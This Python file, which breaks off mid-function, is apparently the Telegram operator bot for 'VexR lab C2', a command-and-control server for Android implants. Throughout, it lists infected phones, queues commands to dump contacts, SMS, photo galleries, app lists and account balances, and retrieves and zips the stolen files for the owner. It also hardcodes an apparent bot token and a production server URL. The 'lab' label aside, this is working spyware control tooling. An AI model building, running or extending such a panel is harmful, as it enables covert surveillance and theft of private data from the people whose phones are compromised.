"""VexR lab C2 — Telegram operator bot (aiogram 3).

A thin client over the C2 operator API. It never touches the implant protocol
or the artifact files: every screen is built from one fresh HTTP call. The one
piece of local state is the Telegram allowlist, kept in the shared settings
table so /arise survives restarts and redeploys.

Setup:
    cp .env.example .env        # bot token + your numeric Telegram user id
    ../venv/bin/python bot.py
"""

from __future__ import annotations

import asyncio
import html
import json
import logging
import os
import re
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Awaitable, Callable
from urllib.parse import quote, unquote

import httpx
from aiogram import BaseMiddleware, Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.client.session.aiohttp import AiohttpSession
from aiogram.enums import ParseMode
from aiogram.exceptions import TelegramAPIError, TelegramBadRequest
from aiogram.filters import Command, CommandObject, CommandStart
from aiogram.types import (
    BufferedInputFile,
    CallbackQuery,
    ErrorEvent,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    InputRichMessage,
    KeyboardButton,
    Message,
    ReplyKeyboardMarkup,
)
from dotenv import load_dotenv

BASE_DIR = Path(__file__).resolve().parent
load_dotenv(BASE_DIR / ".env")

import store  # noqa: E402 - after load_dotenv so VEXR_DB/VEXR_DATA_DIR apply

log = logging.getLogger("vexr.bot")
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
)
logging.getLogger("httpx").setLevel(logging.WARNING)

# ---------------------------------------------------------------------------
# Config
# ---------------------------------------------------------------------------

BOT_TOKEN = (
    os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
    or "9294737540:AAG0S0K-DBKHj2dDM5zhjkCxbDOsJftlAS0"
)
C2_URL = os.environ.get(
    "VEXR_C2_URL", "https://vexr-lab-c2-academic-production.up.railway.app"
).rstrip("/")

# The operator API is private; the web service passes its token to this
# process, and a standalone run reads the same env var.
API_TOKEN = os.environ.get("VEXR_OPERATOR_TOKEN", "").strip()

# Optional. Needed where api.telegram.org is blocked, e.g. socks5://127.0.0.1:10808
TELEGRAM_PROXY = os.environ.get("TELEGRAM_PROXY", "").strip()


def _parse_ids(raw: str) -> set[int]:
    ids: set[int] = set()
    for part in re.split(r"[,\s]+", raw.strip()):
        if not part:
            continue
        try:
            ids.add(int(part))
        except ValueError:
            log.warning("ignoring non-numeric id in TELEGRAM_ALLOWED_IDS: %r", part)
    return ids


OWNER_ID = 8518725161
ALLOWLIST_KEY = "telegram_allowed_ids"
ALLOWED_IDS = _parse_ids(os.environ.get("TELEGRAM_ALLOWED_IDS", "")) | {OWNER_ID}


def _load_saved_ids() -> set[int]:
    raw = store.get_setting(ALLOWLIST_KEY)
    if not raw:
        return set()
    try:
        values = json.loads(raw)
    except ValueError:
        log.warning("ignoring malformed %s setting", ALLOWLIST_KEY)
        return set()
    ids: set[int] = set()
    for value in values:
        try:
            ids.add(int(value))
        except (TypeError, ValueError):
            continue
    return ids


def _persist_ids() -> None:
    """Store everyone except the owner; the owner is never removable."""
    store.set_setting(
        ALLOWLIST_KEY, json.dumps(sorted(ALLOWED_IDS - {OWNER_ID}))
    )


COMMANDS: dict[str, str] = {
    "contacts": "📇 مخاطبین",
    "allsms": "💬 پیامک",
    "gallery": "🖼 گالری",
    "applist": "📦 اپلیکیشن‌ها",
    "balance": "💰 موجودی",
    "discovery": "🔎 همه‌چیز",
}

# How many records a dump may return. "all" removes the cap entirely.
LIMITS: dict[str, str] = {
    "50": "۵۰",
    "200": "۲۰۰",
    "500": "۵۰۰",
    "all": "کل",
}

STATUS = {
    "pending": "در صف",
    "sent": "ارسال‌شده",
    "completed": "تکمیل",
    "expired": "منقضی",
}

BTN_STATS = "📊 وضعیت"
BTN_DEVICES = "📱 دستگاه‌ها"
BTN_FILES = "📁 فایل‌ها"


# ---------------------------------------------------------------------------
# Server client — the only place that knows the URL and HTTP
# ---------------------------------------------------------------------------


class C2Error(RuntimeError):
    """The server could not answer, or answered with an error."""


class C2Client:
    """One shared connection pool for the whole bot lifetime."""

    def __init__(self, base_url: str, token: str = "") -> None:
        headers = {"User-Agent": "vexr-lab-bot/1.0"}
        if token:
            headers["X-Auth-Token"] = token
        self._http = httpx.AsyncClient(
            base_url=base_url,
            timeout=httpx.Timeout(15.0, connect=5.0),
            headers=headers,
        )

    async def close(self) -> None:
        await self._http.aclose()

    async def _json(self, method: str, path: str, **kwargs: Any) -> Any:
        try:
            response = await self._http.request(method, path, **kwargs)
        except httpx.HTTPError as exc:
            raise C2Error(
                f"ارتباط با سرور برقرار نشد ({exc.__class__.__name__})."
            ) from exc
        if response.status_code == 404:
            raise C2Error("پیدا نشد — دستگاه یا فایل وجود ندارد.")
        if response.status_code != 200:
            raise C2Error(
                f"سرور کد {response.status_code} داد: {response.text[:160]}"
            )
        return response.json()

    async def stats(self) -> dict[str, Any]:
        return await self._json("GET", "/api/stats")

    async def devices(self) -> list[dict[str, Any]]:
        return (await self._json("GET", "/api/devices"))["devices"]

    async def device(self, key: str) -> dict[str, Any]:
        return await self._json("GET", f"/api/devices/{quote(key, safe='')}")

    async def send_command(
        self, key: str, command: str, params: str | None = None
    ) -> dict[str, Any]:
        body: dict[str, Any] = {"device_key": key, "command": command}
        if params is not None:
            body["params"] = params
        return await self._json("POST", "/api/command", json=body)

    async def artifacts(
        self, limit: int = 12, kind: str | None = None
    ) -> list[dict[str, Any]]:
        params: dict[str, Any] = {"limit": limit}
        if kind:
            params["kind"] = kind
        data = await self._json("GET", "/api/artifacts", params=params)
        return data["artifacts"]

    async def bundle(self, device_key: str) -> dict[str, Any]:
        """Package the device's latest dump; the server also sends it here."""
        return await self._json(
            "POST", f"/api/devices/{quote(device_key, safe='')}/bundle"
        )

    async def download(self, artifact_id: int) -> tuple[bytes, str, str]:
        try:
            response = await self._http.get(f"/api/artifacts/{artifact_id}/download")
        except httpx.HTTPError as exc:
            raise C2Error(
                f"ارتباط با سرور برقرار نشد ({exc.__class__.__name__})."
            ) from exc
        if response.status_code == 404:
            raise C2Error("فایل پیدا نشد.")
        if response.status_code != 200:
            raise C2Error(
                f"سرور کد {response.status_code} داد: {response.text[:160]}"
            )
        return (
            response.content,
            _filename_from(response, f"artifact_{artifact_id}.bin"),
            response.headers.get("content-type", ""),
        )


_FILENAME_RE = re.compile(
    r"filename\*?=(?:UTF-8'')?\"?([^\";]+)\"?", re.IGNORECASE
)


def _filename_from(response: httpx.Response, fallback: str) -> str:
    """Pull the filename out of Content-Disposition; fall back to a stable name."""
    header = response.headers.get("content-disposition", "")
    match = _FILENAME_RE.search(header)
    if not match:
        return fallback
    return unquote(match.group(1).strip()) or fallback


# ---------------------------------------------------------------------------
# Formatting — pure functions, no network
# ---------------------------------------------------------------------------


def esc(value: Any) -> str:
    if value is None or value == "":
        return "—"
    return html.escape(str(value))


def ago(value: str | None) -> str:
    if not value:
        return "—"
    try:
        seen = datetime.fromisoformat(value)
    except ValueError:
        return "—"
    if seen.tzinfo is None:
        seen = seen.replace(tzinfo=timezone.utc)
    seconds = (datetime.now(timezone.utc) - seen).total_seconds()
    if seconds < 60:
        return "همین حالا"
    if seconds < 3600:
        return f"{int(seconds // 60)} دقیقه پیش"
    if seconds < 86400:
        return f"{int(seconds // 3600)} ساعت پیش"
    return f"{int(seconds // 86400)} روز پیش"


def size(value: int | float | None) -> str:
    n = int(value or 0)
    if n < 1024:
        return f"{n} B"
    if n < 1024 * 1024:
        return f"{n / 1024:.1f} KB"
    return f"{n / (1024 * 1024):.1f} MB"


# ---------------------------------------------------------------------------
# Rich messages (Bot API 10.1 sendRichMessage)
#
# Every screen is a small rich document: a heading, an optional table or list,
# and a dimmed footer for hints. The content is right-to-left Persian, so
# is_rtl is set on every send. rich_to_html() degrades the same document to the
# classic inline tags for servers or clients that cannot render rich content.
# ---------------------------------------------------------------------------

_HEADING_RE = re.compile(r"<h[1-6][^>]*>(.*?)</h[1-6]>", re.S)


def rich(html_text: str) -> InputRichMessage:
    """A right-to-left rich message built from an HTML fragment."""
    return InputRichMessage(html=html_text, is_rtl=True)


def rich_to_html(value: str) -> str:
    """Flatten a rich document to the classic Telegram HTML subset.

    Headings, lists, tables and collapsible sections have no legacy
    equivalent, so they are collapsed to a readable flat shape. Only used as a
    fallback when the server refuses sendRichMessage.
    """
    text = _HEADING_RE.sub(r"<b>\1</b>\n", value)
    text = text.replace("<br/>", "\n").replace("<br>", "\n")
    # collapsible sections: keep the summary as a bold line, drop the tags
    text = re.sub(r"</?details[^>]*>", "", text)
    text = re.sub(r"<summary>(.*?)</summary>", r"<b>\1</b>\n", text, flags=re.S)
    # tables: join cells with a separator, one row per line
    text = text.replace("<li>", "• ")
    text = re.sub(r"</t[dh]>", " · ", text)
    text = re.sub(r"<t[dh][^>]*>", "", text)
    text = re.sub(r"</(?:li|p|tr|ul|ol|table|footer)>", "\n", text)
    text = re.sub(r"</?(?:ul|ol|table|tr|footer|p)[^>]*>", "", text)
    text = re.sub(r"[ \t]*·[ \t]*(?=\n)", "", text)
    text = re.sub(r"[ \t]+\n", "\n", text)
    text = re.sub(r"\n{3,}", "\n\n", text)
    return text.strip()


def stats_view(
    stats: dict[str, Any],
) -> tuple[InputRichMessage, InlineKeyboardMarkup | None]:
    return (
        rich(
            "<h2>📊 وضعیت سرور</h2>"
            "<table bordered striped>"
            f"<tr><td>🟢 آنلاین</td><td>{stats.get('online', 0)} از {stats.get('devices', 0)}</td></tr>"
            f"<tr><td>📡 بیکن‌ها</td><td>{stats.get('beacons', 0)}</td></tr>"
            f"<tr><td>📁 فایل‌ها</td><td>{stats.get('artifacts', 0)}</td></tr>"
            f"<tr><td>⏳ در انتظار</td><td>{stats.get('commands_pending', 0)}</td></tr>"
            f"<tr><td>✅ تکمیل‌شده</td><td>{stats.get('commands_completed', 0)}</td></tr>"
            "</table>"
        ),
        None,
    )


def devices_view(
    devices: list[dict[str, Any]],
) -> tuple[InputRichMessage, InlineKeyboardMarkup | None]:
    if not devices:
        return (
            rich(
                "<h2>📱 دستگاه‌ها</h2>"
                "<p>هیچ دستگاهی وصل نیست.</p>"
                "<footer>اپلیکیشن lab را روی گوشی باز کن؛ هر ۳۰ ثانیه بیکن می‌زند.</footer>"
            ),
            None,
        )

    rows: list[str] = []
    buttons: list[list[InlineKeyboardButton]] = []
    for device in devices:
        online = bool(device.get("online"))
        dot = "🟢" if online else "🔴"
        model = esc(device.get("model") or "ناشناس")
        rows.append(
            f"<tr><td>{dot} {model}</td>"
            f"<td>{'آنلاین' if online else 'آفلاین'}</td>"
            f"<td>{ago(device.get('last_seen'))}</td></tr>"
        )
        label = (device.get("model") or "ناشناس")[:40]
        buttons.append(
            [
                InlineKeyboardButton(
                    text=f"{dot} {label}",
                    callback_data=f"dev:{device['device_key']}",
                )
            ]
        )

    doc = rich(
        f"<h2>📱 دستگاه‌ها ({len(devices)})</h2>"
        "<table bordered striped>"
        "<tr><th>دستگاه</th><th>وضعیت</th><th>آخرین ارتباط</th></tr>"
        + "".join(rows)
        + "</table>"
    )
    return doc, InlineKeyboardMarkup(inline_keyboard=buttons)


def device_card(payload: dict[str, Any], key: str | None = None) -> InputRichMessage:
    device = payload.get("device") or {}
    online = bool(device.get("online"))
    model = esc(device.get("model") or "ناشناس")
    status = "🟢 آنلاین" if online else "🔴 آفلاین"
    current_limit = LIMITS.get(limit_for(key or ""), "کل")

    parts = [
        f"<h2>📱 {model}</h2>",
        f"<p>{esc(device.get('manufacturer'))} · Android {esc(device.get('android_ver'))}"
        f" · {status} · آخرین ارتباط {ago(device.get('last_seen'))}</p>",
        "<table bordered striped>"
        f"<tr><td>📡 بیکن</td><td>{device.get('beacons', 0)}</td></tr>"
        f"<tr><td>📁 فایل</td><td>{device.get('artifacts', 0)}</td></tr>"
        f"<tr><td>⏳ در انتظار</td><td>{device.get('commands_pending', 0)}</td></tr>"
        f"<tr><td>🔢 تعداد هر دامپ</td><td>{current_limit}</td></tr>"
        "</table>",
    ]

    beacons = payload.get("beacons") or []
    if beacons:
        last = beacons[0]
        parts.append(
            f"<footer>آخرین بیکن: {esc(last.get('action'))} · {esc(last.get('transport'))}</footer>"
        )

    commands = payload.get("commands") or []
    if commands:
        parts.append("<h3>آخرین دستورها</h3>")
        rows = []
        for command in commands[:5]:
            status_label = STATUS.get(
                command.get("status"), esc(command.get("status"))
            )
            rows.append(
                f"<tr><td>{esc(command.get('command'))}</td>"
                f"<td>{status_label}</td>"
                f"<td>{ago(command.get('created_at'))}</td></tr>"
            )
        parts.append(
            "<table bordered striped>"
            "<tr><th>دستور</th><th>وضعیت</th><th>زمان</th></tr>"
            + "".join(rows)
            + "</table>"
        )
    else:
        parts.append("<footer>دستوری ثبت نشده.</footer>")

    return rich("".join(parts))


_KIND_ICON = {
    "contacts": "👤",
    "sms": "💬",
    "calllog": "📞",
    "image": "🖼",
    "apps": "📱",
    "archive": "🗜",
    "text": "📄",
    "other": "📎",
    "bundle": "📦",
}


def _files_back_row(target: str) -> list[InlineKeyboardButton]:
    label = "📎 فایل‌های تکی" if target == "files:raw" else "📦 بسته‌ها"
    return [InlineKeyboardButton(text=label, callback_data=target)]


def bundles_view(
    items: list[dict[str, Any]],
) -> tuple[InputRichMessage, InlineKeyboardMarkup | None]:
    """The default files screen: complete ZIP bundles, one per dump."""
    bundles = [item for item in items if item.get("kind") == "bundle"][:8]
    rows: list[list[InlineKeyboardButton]] = [_files_back_row("files:raw")]
    if not bundles:
        return (
            rich(
                "<h2>📁 فایل‌ها</h2>"
                "<p>هنوز بسته‌ای ساخته نشده.</p>"
                "<footer>بعد از هر دامپ، خودکار یک ZIP از تمام فایل‌هایش ساخته و برایت فرستاده می‌شود.</footer>"
            ),
            InlineKeyboardMarkup(inline_keyboard=rows),
        )

    table: list[str] = []
    for item in bundles:
        name = item.get("filename") or f"bundle_{item.get('id')}"
        table.append(
            f"<tr><td>📦 {esc(name)}</td>"
            f"<td>{size(item.get('size_bytes'))}</td>"
            f"<td>{ago(item.get('received_at'))}</td></tr>"
        )
        rows.append(
            [
                InlineKeyboardButton(
                    text=f"📦 {name[:40]}", callback_data=f"file:{item.get('id')}"
                )
            ]
        )
    doc = rich(
        f"<h2>📁 بسته‌های فایل ({len(bundles)})</h2>"
        "<table bordered striped>"
        "<tr><th>بسته</th><th>حجم</th><th>زمان</th></tr>" + "".join(table) + "</table>"
    )
    return doc, InlineKeyboardMarkup(inline_keyboard=rows)


def files_view(
    items: list[dict[str, Any]],
) -> tuple[InputRichMessage, InlineKeyboardMarkup | None]:
    """The raw file list, kept for uploads that never joined a command."""
    back = InlineKeyboardMarkup(inline_keyboard=[_files_back_row("files:bundles")])
    if not items:
        return (
            rich(
                "<h2>📁 فایل‌ها</h2>"
                "<p>هنوز فایلی نیامده.</p>"
                "<footer>نتیجهٔ هر دستور به‌صورت فایل برمی‌گردد و اینجا ظاهر می‌شود.</footer>"
            ),
            back,
        )

    rows: list[str] = []
    buttons: list[list[InlineKeyboardButton]] = []
    for item in items:
        name = item.get("filename") or f"artifact_{item.get('id')}"
        icon = _KIND_ICON.get(str(item.get("kind") or "other"), "📄")
        rows.append(
            f"<tr><td>{icon} {esc(name)}</td>"
            f"<td>{size(item.get('size_bytes'))}</td>"
            f"<td>{ago(item.get('received_at'))}</td></tr>"
        )
        buttons.append(
            [
                InlineKeyboardButton(
                    text=f"{icon} {name[:40]}",
                    callback_data=f"file:{item.get('id')}",
                )
            ]
        )
    buttons.append(_files_back_row("files:bundles"))

    doc = rich(
        f"<h2>📁 فایل‌های تکی ({len(items)})</h2>"
        "<table bordered striped>"
        "<tr><th>نام</th><th>حجم</th><th>زمان</th></tr>"
        + "".join(rows)
        + "</table>"
    )
    return doc, InlineKeyboardMarkup(inline_keyboard=buttons)


# Selected record cap per device, e.g. {"abc123": "all"}. Defaults to "all" so
# a dump is never silently truncated (the old build capped at 1000/950/200).
DEVICE_LIMITS: dict[str, str] = {}


def limit_for(key: str) -> str:
    return DEVICE_LIMITS.get(key, "all")


def load_device_limits() -> None:
    """Restore per-device caps so a redeploy does not reset them to a default."""
    raw = store.get_setting("device_limits")
    if not raw:
        return
    try:
        saved = json.loads(raw)
    except (TypeError, ValueError):
        return
    if isinstance(saved, dict):
        DEVICE_LIMITS.update(
            {str(k): str(v) for k, v in saved.items() if str(v) in LIMITS}
        )


def save_device_limits() -> None:
    store.set_setting("device_limits", json.dumps(DEVICE_LIMITS))


def limit_params(key: str) -> str:
    value = limit_for(key)
    return json.dumps({"count": "all" if value == "all" else value})


def command_keyboard(key: str) -> InlineKeyboardMarkup:
    items = list(COMMANDS.items())
    rows: list[list[InlineKeyboardButton]] = []
    for index in range(0, len(items), 2):
        rows.append(
            [
                InlineKeyboardButton(
                    text=label, callback_data=f"cmd:{key}:{name}"
                )
                for name, label in items[index : index + 2]
            ]
        )
    current = limit_for(key)
    limit_row = [
        InlineKeyboardButton(
            text=("• " if value == current else "") + label,
            callback_data=f"lim:{key}:{value}",
        )
        for value, label in LIMITS.items()
    ]
    rows.append(limit_row)
    rows.append(
        [
            InlineKeyboardButton(
                text="📦 ساخت ZIP از دامپ آخر", callback_data=f"zip:{key}"
            )
        ]
    )
    rows.append([InlineKeyboardButton(text="⬅️ بازگشت", callback_data="devs")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def is_photo(name: str, content_type: str, size_bytes: int) -> bool:
    if size_bytes > 10 * 1024 * 1024:  # Telegram's photo limit
        return False
    if content_type.startswith("image/"):
        return True
    return name.lower().endswith((".jpg", ".jpeg", ".png", ".webp"))


def start_view() -> InputRichMessage:
    return rich(
        "<h1>🤖 VexR Lab C2</h1>"
        "<p>از دکمه‌های پایین استفاده کن، یا یکی از دستورها:</p>"
        "<table bordered striped>"
        "<tr><td>📊 <code>/stats</code></td><td>وضعیت سرور</td></tr>"
        "<tr><td>📱 <code>/devices</code></td><td>لیست دستگاه‌ها</td></tr>"
        "<tr><td>📁 <code>/files</code></td><td>آخرین فایل‌ها</td></tr>"
        "<tr><td>🔑 <code>/token</code></td><td>توکن ورود داشبورد</td></tr>"
        "<tr><td>👥 <code>/arise</code></td><td>مدیریت دسترسی (مالک)</td></tr>"
        "</table>"
        "<details><summary>دستورهای مستقیم</summary>"
        "<p><code>/cmd &lt;device_key&gt; &lt;command&gt;</code> — فرستادن دستور</p>"
        "<p><code>/get &lt;artifact_id&gt;</code> — دریافت فایل</p>"
        "</details>"
    )

MAIN_KEYBOARD = ReplyKeyboardMarkup(
    keyboard=[
        [KeyboardButton(text=BTN_STATS), KeyboardButton(text=BTN_DEVICES)],
        [KeyboardButton(text=BTN_FILES)],
    ],
    resize_keyboard=True,
)


# ---------------------------------------------------------------------------
# Dispatcher, allowlist, error handling
# ---------------------------------------------------------------------------

dp = Dispatcher()


class AllowlistMiddleware(BaseMiddleware):
    """Answer only the configured Telegram user ids; ignore everyone else."""

    async def __call__(
        self,
        handler: Callable[[Message | CallbackQuery, dict[str, Any]], Awaitable[Any]],
        event: Message | CallbackQuery,
        data: dict[str, Any],
    ) -> Any:
        user = event.from_user
        allowed = user is not None and user.id in ALLOWED_IDS
        log.info(
            "update from id=%s username=%s allowed=%s",
            getattr(user, "id", "?"),
            getattr(user, "username", "?"),
            allowed,
        )
        if allowed:
            return await handler(event, data)

        # Setup aid: a stranger pressing /start learns their own numeric id,
        # which is how the operator finds the number for the allowlist.
        if isinstance(event, Message) and (event.text or "").startswith("/start"):
            try:
                await event.answer(
                    "⛔️ این ربات خصوصی است.\n"
                    f"آیدی عددی شما: <code>{getattr(user, 'id', '?')}</code>"
                )
            except Exception:  # noqa: BLE001 - the gate must never fail
                log.exception("could not send the deny hint")
        return None


dp.message.outer_middleware(AllowlistMiddleware())
dp.callback_query.outer_middleware(AllowlistMiddleware())


@dp.errors()
async def on_error(event: ErrorEvent) -> bool:
    error = event.exception
    log.exception("handler failed", exc_info=error)

    if event.update.callback_query is not None:
        try:
            await event.update.callback_query.answer()
        except Exception:  # noqa: BLE001 - best effort
            pass

    message = event.update.message
    if message is None and event.update.callback_query is not None:
        message = event.update.callback_query.message
    if message is not None:
        text = (
            str(error)
            if isinstance(error, C2Error)
            else "خطای غیرمنتظره رخ داد. لاگ ربات را ببین."
        )
        try:
            await message.answer(f"⚠️ {text}")
        except Exception:  # noqa: BLE001 - never fail inside the error handler
            log.exception("could not deliver the error message")
    return True


def _html_chunks(value: str, limit: int = 4000) -> list[str]:
    """Flatten a rich document and split it under the legacy 4096-char cap."""
    text = rich_to_html(value)
    if len(text) <= limit:
        return [text]
    chunks: list[str] = []
    rest = text
    while len(rest) > limit:
        cut = rest.rfind("\n", 0, limit)
        if cut < limit // 2:
            cut = rest.rfind(" ", 0, limit)
        if cut < limit // 2:
            cut = limit
        piece = rest[:cut].strip()
        if piece:
            chunks.append(piece)
        rest = rest[cut:].strip()
    if rest:
        chunks.append(rest)
    return chunks


async def answer_rich(
    message: Message,
    rich_message: InputRichMessage,
    markup: InlineKeyboardMarkup | None = None,
) -> None:
    """Send a rich message, falling back to classic HTML if the server refuses it."""
    try:
        await message.answer_rich(rich_message, reply_markup=markup)
    except TelegramAPIError as exc:
        log.warning("rich send refused (%s); falling back to HTML", exc)
        for index, chunk in enumerate(_html_chunks(rich_message.html or "")):
            await message.answer(
                chunk, reply_markup=markup if index == 0 else None
            )


async def edit_rich(
    message: Message,
    rich_message: InputRichMessage,
    markup: InlineKeyboardMarkup | None = None,
) -> None:
    """Edit a message into a rich document, degrading to HTML when needed."""
    try:
        await message.edit_text(
            rich_message=rich_message, reply_markup=markup, parse_mode=None
        )
        return
    except TelegramBadRequest as exc:
        if "not modified" in str(exc):
            return
        log.warning("rich edit refused (%s); falling back to HTML", exc)
    except TelegramAPIError as exc:
        log.warning("rich edit refused (%s); falling back to HTML", exc)

    chunks = _html_chunks(rich_message.html or "")
    try:
        await message.edit_text(chunks[0], reply_markup=markup)
    except TelegramBadRequest as exc:
        if "not modified" not in str(exc):
            raise
    for chunk in chunks[1:]:
        await message.answer(chunk)


_active_bot: Bot | None = None


async def deliver_archive(path: Path, caption: str = "") -> bool:
    """Send a finished ZIP to the owner. False when the bot is not running."""
    bot = _active_bot
    if bot is None:
        return False
    try:
        await bot.send_document(
            OWNER_ID,
            BufferedInputFile(path.read_bytes(), filename=path.name),
            caption=caption[:1024] or None,
        )
        return True
    except TelegramAPIError as exc:
        log.warning("archive delivery failed (%s)", exc)
        return False


async def send_artifact(message: Message, c2: C2Client, artifact_id: int) -> None:
    data, name, content_type = await c2.download(artifact_id)
    upload = BufferedInputFile(data, filename=name)
    caption = f"{esc(name)} · {size(len(data))}"
    if is_photo(name, content_type, len(data)):
        await message.answer_photo(upload, caption=caption)
    else:
        await message.answer_document(upload, caption=caption)


# ---------------------------------------------------------------------------
# Handlers
# ---------------------------------------------------------------------------


@dp.message(CommandStart())
async def on_start(message: Message) -> None:
    await answer_rich(message, start_view(), MAIN_KEYBOARD)


@dp.message(Command("token"))
async def on_token(message: Message, operator_token: str) -> None:
    if not operator_token:
        await message.answer(
            "توکن اپراتور تنظیم نشده. در سرویس Railway متغیر "
            "<code>VEXR_OPERATOR_TOKEN</code> را بگذار."
        )
        return
    await answer_rich(
        message,
        rich(
            "<h2>🔑 توکن داشبورد</h2>"
            f"<p><code>{esc(operator_token)}</code></p>"
            "<footer>در صفحهٔ ورود داشبورد بگذار، بعد این پیام را پاک کن.</footer>"
        ),
    )


@dp.message(Command("arise"))
async def on_arise(message: Message, command: CommandObject) -> None:
    """Owner-only allowlist management: /arise [id | -id]."""
    user = message.from_user
    if user is None or user.id != OWNER_ID:
        await message.answer("⛔️ فقط مالک ربات می‌تواند دسترسی‌ها را تغییر دهد.")
        return

    args = (command.args or "").strip()
    if not args:
        extra = sorted(ALLOWED_IDS - {OWNER_ID})
        if extra:
            body = "<h3>کاربران مجاز</h3><table bordered striped>" + "".join(
                f"<tr><td><code>{i}</code></td></tr>" for i in extra
            ) + "</table>"
        else:
            body = "<p>هیچ‌کس دیگری دسترسی ندارد.</p>"
        await answer_rich(
            message,
            rich(
                "<h2>👥 دسترسی ربات</h2>"
                f"<p>مالک: <code>{OWNER_ID}</code></p>"
                f"{body}"
                "<details><summary>نحوهٔ مدیریت</summary>"
                "<p>افزودن: <code>/arise 123456789</code></p>"
                "<p>حذف: <code>/arise -123456789</code></p>"
                "</details>"
            ),
        )
        return

    raw = args.split()[0]
    try:
        value = int(raw)
    except ValueError:
        await message.answer(
            "آیدی باید عددی باشد.\nمثال: <code>/arise 123456789</code>"
        )
        return

    remove = value < 0
    target = abs(value)
    if target == 0:
        await message.answer("این آیدی معتبر نیست.")
        return

    if remove:
        if target == OWNER_ID:
            await message.answer("مالک ربات همیشه دسترسی دارد و حذف نمی‌شود.")
            return
        if target not in ALLOWED_IDS:
            await message.answer(f"<code>{target}</code> در لیست نیست.")
            return
        ALLOWED_IDS.discard(target)
        _persist_ids()
        await message.answer(f"❌ دسترسی <code>{target}</code> حذف شد.")
        return

    if target == OWNER_ID:
        await message.answer("این آیدی خودت است و همیشه دسترسی دارد.")
        return
    if target in ALLOWED_IDS:
        await message.answer(f"<code>{target}</code> از قبل دسترسی دارد.")
        return
    ALLOWED_IDS.add(target)
    _persist_ids()
    await message.answer(
        f"✅ <code>{target}</code> حالا به ربات دسترسی دارد.\n"
        "از این به بعد می‌تواند /start بزند."
    )


@dp.message(Command("stats"))
@dp.message(F.text == BTN_STATS)
async def on_stats(message: Message, c2: C2Client) -> None:
    doc, markup = stats_view(await c2.stats())
    await answer_rich(message, doc, markup)


@dp.message(Command("devices"))
@dp.message(F.text == BTN_DEVICES)
async def on_devices(message: Message, c2: C2Client) -> None:
    doc, markup = devices_view(await c2.devices())
    await answer_rich(message, doc, markup)


@dp.message(Command("device"))
async def on_device_direct(
    message: Message, command: CommandObject, c2: C2Client
) -> None:
    key = (command.args or "").strip()
    if not key:
        await message.answer("استفاده: <code>/device &lt;device_key&gt;</code>")
        return
    await answer_rich(
        message, device_card(await c2.device(key), key), command_keyboard(key)
    )


@dp.callback_query(F.data == "devs")
async def on_back(callback: CallbackQuery, c2: C2Client) -> None:
    doc, markup = devices_view(await c2.devices())
    if callback.message is not None:
        await edit_rich(callback.message, doc, markup)
    await callback.answer()


@dp.callback_query(F.data.startswith("dev:"))
async def on_device(callback: CallbackQuery, c2: C2Client) -> None:
    key = (callback.data or "").split(":", 1)[1]
    if callback.message is not None:
        await edit_rich(
            callback.message,
            device_card(await c2.device(key), key),
            command_keyboard(key),
        )
    await callback.answer()


@dp.callback_query(F.data.startswith("cmd:"))
async def on_command(callback: CallbackQuery, c2: C2Client) -> None:
    _, key, command = (callback.data or "").split(":", 2)
    if command not in COMMANDS:
        await callback.answer("دستور ناشناس", show_alert=True)
        return
    result = await c2.send_command(key, command, limit_params(key))
    await callback.answer("ثبت شد ✅")
    if callback.message is not None:
        await answer_rich(
            callback.message,
            rich(
                f"<h3>✅ {esc(command)}</h3>"
                f"<p>برای <code>{esc(key)}</code> در صف گذاشته شد (id {result.get('id')}).</p>"
                "<table bordered striped>"
                f"<tr><td>تعداد</td><td>{esc(LIMITS.get(limit_for(key), 'کل'))}</td></tr>"
                "</table>"
                "<footer>با بیکن بعدی به گوشی می‌رسد؛ نتیجه در /files ظاهر می‌شود.</footer>"
            ),
        )


@dp.callback_query(F.data.startswith("lim:"))
async def on_limit(callback: CallbackQuery, c2: C2Client) -> None:
    _, key, value = (callback.data or "").split(":", 2)
    if value not in LIMITS:
        await callback.answer("مقدار ناشناس", show_alert=True)
        return
    DEVICE_LIMITS[key] = value
    save_device_limits()
    await callback.answer(f"تعداد: {LIMITS[value]}")
    if callback.message is not None:
        await edit_rich(
            callback.message,
            device_card(await c2.device(key), key),
            command_keyboard(key),
        )


@dp.message(Command("cmd"))
async def on_cmd_direct(
    message: Message, command: CommandObject, c2: C2Client
) -> None:
    parts = (command.args or "").split()
    allowed = "، ".join(f"<code>{name}</code>" for name in COMMANDS)
    if len(parts) < 2:
        await message.answer(
            "استفاده: <code>/cmd &lt;device_key&gt; &lt;command&gt; [params]</code>\n\n"
            f"دستورهای مجاز: {allowed}\n"
            "مثال پارامتر: <code>{\"count\":\"500\"}</code> یا <code>{\"count\":\"all\"}</code>"
        )
        return
    key, name = parts[0], parts[1]
    # Re-join everything after the command so a hand-typed JSON object survives
    # spaces: {"count": "all"} would otherwise split into three tokens.
    params = " ".join(parts[2:]) if len(parts) > 2 else None
    if name not in COMMANDS:
        await message.answer(f"دستور ناشناس. مجازها: {allowed}")
        return
    result = await c2.send_command(key, name, params)
    await answer_rich(
        message,
        rich(
            f"<h3>✅ {esc(name)}</h3>"
            f"<p>برای <code>{esc(key)}</code>"
            + (f" با پارامتر <code>{esc(params)}</code>" if params else "")
            + f" در صف گذاشته شد (id {result.get('id')}).</p>"
        ),
    )


@dp.message(Command("files"))
@dp.message(F.text == BTN_FILES)
async def on_files(message: Message, c2: C2Client) -> None:
    doc, markup = bundles_view(await c2.artifacts(8, kind="bundle"))
    await answer_rich(message, doc, markup)


@dp.callback_query(F.data == "files:raw")
async def on_files_raw(callback: CallbackQuery, c2: C2Client) -> None:
    doc, markup = files_view(await c2.artifacts(12))
    if callback.message is not None:
        await edit_rich(callback.message, doc, markup)
    await callback.answer()


@dp.callback_query(F.data == "files:bundles")
async def on_files_bundles(callback: CallbackQuery, c2: C2Client) -> None:
    doc, markup = bundles_view(await c2.artifacts(8, kind="bundle"))
    if callback.message is not None:
        await edit_rich(callback.message, doc, markup)
    await callback.answer()


@dp.callback_query(F.data.startswith("zip:"))
async def on_zip(callback: CallbackQuery, c2: C2Client) -> None:
    key = (callback.data or "").split(":", 1)[1]
    await callback.answer("در حال ساخت ZIP…")
    result = await c2.bundle(key)
    if callback.message is None:
        return
    archives = result.get("archives") or []
